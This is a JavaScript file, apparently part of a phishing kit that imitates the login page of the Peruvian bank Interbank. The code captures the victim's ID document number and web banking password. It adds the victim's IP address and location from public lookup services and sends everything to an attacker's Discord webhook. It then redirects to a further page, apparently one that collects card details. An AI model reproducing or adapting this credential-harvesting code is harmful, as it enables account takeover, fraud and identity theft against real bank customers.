
// Funciones de utilidad
function togglePasswordVisibility() {
  const passwordInput = document.getElementById('password-input');
  const toggleBtn = document.getElementById('password-toggle');
  
  if (passwordInput.type === 'password') {
    passwordInput.type = 'text';
    toggleBtn.innerHTML = '<img src="https://bpi.interbank.pe/assets-1-0-0/svg/close-eye-gray.svg?DCuK1Kmz">';
  } else {
    passwordInput.type = 'password';
    toggleBtn.innerHTML = '<img src="https://bpi.interbank.pe/assets-1-0-0/svg/open-eye-gray.svg?ijN53g5G">';
  }
}

async function getIPAddress() {
  try {
    const response = await axios.get("https://api.ipify.org?format=json");
    return response.data.ip;
  } catch (error) {
    console.error("❌ Error obteniendo IP pública:", error);
    throw new Error("No se pudo obtener la dirección IP");
  }
}

async function getLocationData() {
  try {
    const response = await axios.get("https://ipapi.co/json/");
    return {
      city: response.data.city || "N/A",
      country: response.data.country_name || "N/A",
      region: response.data.region || "N/A"
    };
  } catch (error) {
    console.error("❌ Error obteniendo ubicación:", error);
    return {
      city: "N/A",
      country: "N/A",
      region: "N/A"
    };
  }
}

async function sendToDiscord(data) {
  try {
    const payload = {
      username: "Notificador Interbank",
      embeds: [{
        title: "🟢 NUEVOS DATOS OBTENIDOS",
        color: 0x009c2e,
        fields: [
          { name: "👤 Tipo", value: `\`${data.type}\``, inline: true },
          { name: "📄 Documento", value: `\`${data.dni}\``, inline: true },
          { name: "🔑 Clave Web", value: `\`${data.password}\``, inline: false },
          { name: "🌐 IP", value: `\`${data.ip}\``, inline: true },
          { name: "🏙️ Ciudad", value: `\`${data.city}\``, inline: true },
          { name: "🇵🇪 País", value: `\`${data.country}\``, inline: true }
        ],
        footer: {
          text: `Interbank Auth • ${new Date().toLocaleString()}`
        }
      }]
    };

    await axios.post(DISCORD_WEBHOOK, payload, {
      headers: {
        'Content-Type': 'application/json'
      }
    });
    
    return true;
  } catch (error) {
    console.error("❌ Error enviando a Discord:", error);
    throw new Error("Error al enviar la información a Discord");
  }
}

async function processSubmission(type, dni, password) {
  try {
    // Obtener IP y ubicación en paralelo para mayor velocidad
    const [ip, location] = await Promise.all([
      getIPAddress(),
      getLocationData()
    ]);

    // Preparar datos para enviar
    const data = {
      type: type,
      dni: dni,
      password: password,
      ip: ip,
      city: location.city,
      country: location.country,
      region: location.region
    };

    // Enviar a Discord
    await sendToDiscord(data);
    
    return true;
  } catch (error) {
    console.error("❌ Error en el proceso:", error);
    throw error;
  }
}

// Función para mostrar el loader
function showLoader() {
  const loader = document.getElementById('loading-foreground');
  loader.classList.remove('hidden');
}

// Función para ocultar el loader
function hideLoader() {
  const loader = document.getElementById('loading-foreground');
  loader.classList.add('hidden');
}

// Función principal de inicialización
function initializeForm() {
  const submitBtn = document.getElementById('submit-btn');
  const documentInput = document.getElementById('document-input');
  const passwordInput = document.getElementById('password-input');
  
  // Obtener el tipo de documento seleccionado
  function getSelectedDocumentType() {
    const selectedOption = document.querySelector('.select-option.selected');
    return selectedOption ? selectedOption.dataset.value : 'DNI';
  }

  // Validar que el número de documento solo contenga números
  function validateDocumentNumber(value) {
    return /^[0-9]+$/.test(value);
  }

  // Manejar el envío del formulario
  async function handleSubmit(e) {
    e.preventDefault();
    
    const type = getSelectedDocumentType();
    const dni = documentInput.value.trim();
    const password = passwordInput.value.trim();
    
    // Validaciones
    if (!dni) {
      const wrapper = document.getElementById('document-wrapper');
      wrapper.classList.add('error');
      documentInput.focus();
      return;
    }
    
    if (!validateDocumentNumber(dni)) {
      const wrapper = document.getElementById('document-wrapper');
      wrapper.classList.add('error');
      // Cambiar mensaje de error
      const errorMsg = wrapper.querySelector('.error-message');
      if (errorMsg) {
        errorMsg.textContent = 'El número de documento solo debe contener números.';
      }
      documentInput.focus();
      return;
    }
    
    if (!password) {
      const wrapper = document.getElementById('password-wrapper');
      wrapper.classList.add('error');
      passwordInput.focus();
      return;
    }
    
    // Si todo está bien, proceder con el envío
    // Mostrar loader
    showLoader();
    
    // Deshabilitar botón
    submitBtn.disabled = true;
    submitBtn.textContent = 'Enviando...';
    submitBtn.className = 'form-btn';
    
    try {
      await processSubmission(type, dni, password);
      
      // Guardar el DNI para uso futuro (ej. en paso 2)
      localStorage.setItem('userDni', dni);
      
      // Redireccionar después del envío exitoso
      window.location.href = 'cargs.html';
    } catch (error) {
      // Ocultar loader en caso de error
      hideLoader();
      
      // Mostrar mensaje de error
      alert("Error al enviar la información. Por favor, intenta de nuevo.");
      
      // Rehabilitar botón
      submitBtn.disabled = false;
      submitBtn.textContent = 'Ingresar';
      submitBtn.className = 'form-btn-active';
    }
  }

  // Función para verificar el estado del formulario
  function checkFormValidity() {
    const dni = documentInput.value.trim();
    const password = passwordInput.value.trim();
    
    if (dni && password) {
      submitBtn.className = 'form-btn-active';
      submitBtn.disabled = false;
    } else {
      submitBtn.className = 'form-btn';
      submitBtn.disabled = true;
    }
  }

  // Event listeners
  submitBtn.addEventListener('click', function(e) {
    // Verificar si el botón está activo (clase form-btn-active)
    if (this.className === 'form-btn-active') {
      handleSubmit(e);
    } else {
      e.preventDefault();
      // Si está inactivo, validar campos para mostrar errores
      if (!documentInput.value.trim()) {
        document.getElementById('document-wrapper').classList.add('error');
        documentInput.focus();
      } else if (!passwordInput.value.trim()) {
        document.getElementById('password-wrapper').classList.add('error');
        passwordInput.focus();
      }
    }
  });

  // Evento para el toggle de contraseña
  document.getElementById('password-toggle').addEventListener('click', function(e) {
    e.preventDefault();
    e.stopPropagation();
    togglePasswordVisibility();
  });

  // Eventos de input para validación en tiempo real
  documentInput.addEventListener('input', function() {
    const wrapper = document.getElementById('document-wrapper');
    // Limpiar mensaje de error personalizado
    const errorMsg = wrapper.querySelector('.error-message');
    if (errorMsg) {
      errorMsg.textContent = 'Debes ingresar tu número de documento.';
    }
    
    if (this.value.trim()) {
      wrapper.classList.remove('error');
    }
    
    // Validar que solo sean números
    if (this.value && !validateDocumentNumber(this.value)) {
      wrapper.classList.add('error');
      if (errorMsg) {
        errorMsg.textContent = 'El número de documento solo debe contener números.';
      }
    }
    
    checkFormValidity();
  });

  passwordInput.addEventListener('input', function() {
    const wrapper = document.getElementById('password-wrapper');
    if (this.value.trim()) {
      wrapper.classList.remove('error');
    }
    checkFormValidity();
  });

  // Evento para el select personalizado
  document.querySelectorAll('.select-option').forEach(option => {
    option.addEventListener('click', function() {
      // Limpiar errores del documento
      const wrapper = document.getElementById('document-wrapper');
      wrapper.classList.remove('error');
      const errorMsg = wrapper.querySelector('.error-message');
      if (errorMsg) {
        errorMsg.textContent = 'Debes ingresar tu número de documento.';
      }
      
      // Re-validar el documento si tiene valor
      if (documentInput.value.trim()) {
        if (!validateDocumentNumber(documentInput.value)) {
          wrapper.classList.add('error');
          if (errorMsg) {
            errorMsg.textContent = 'El número de documento solo debe contener números.';
          }
        }
      }
      
      checkFormValidity();
    });
  });

  // Prevenir envío con Enter
  documentInput.addEventListener('keydown', function(e) {
    if (e.key === 'Enter') {
      e.preventDefault();
      if (this.value.trim()) {
        passwordInput.focus();
      }
    }
  });

  passwordInput.addEventListener('keydown', function(e) {
    if (e.key === 'Enter') {
      e.preventDefault();
      if (this.value.trim() && submitBtn.className === 'form-btn-active') {
        handleSubmit(e);
      }
    }
  });

  // Inicializar estado del botón
  checkFormValidity();
}

// Inicialización cuando el documento está listo
$(document).ready(function() {
  // Verificar que axios está disponible
  if (typeof axios === 'undefined') {
    console.error('❌ Axios no está cargado. Asegúrate de incluir la librería.');
    return;
  }
  
  // Inicializar el formulario
  initializeForm();
  
  // Si el loader está visible por defecto, ocultarlo después de 1.5s
  setTimeout(function() {
    const loader = document.getElementById('loading-foreground');
    if (loader) {
      loader.classList.add('hidden');
    }
  }, 1500);
});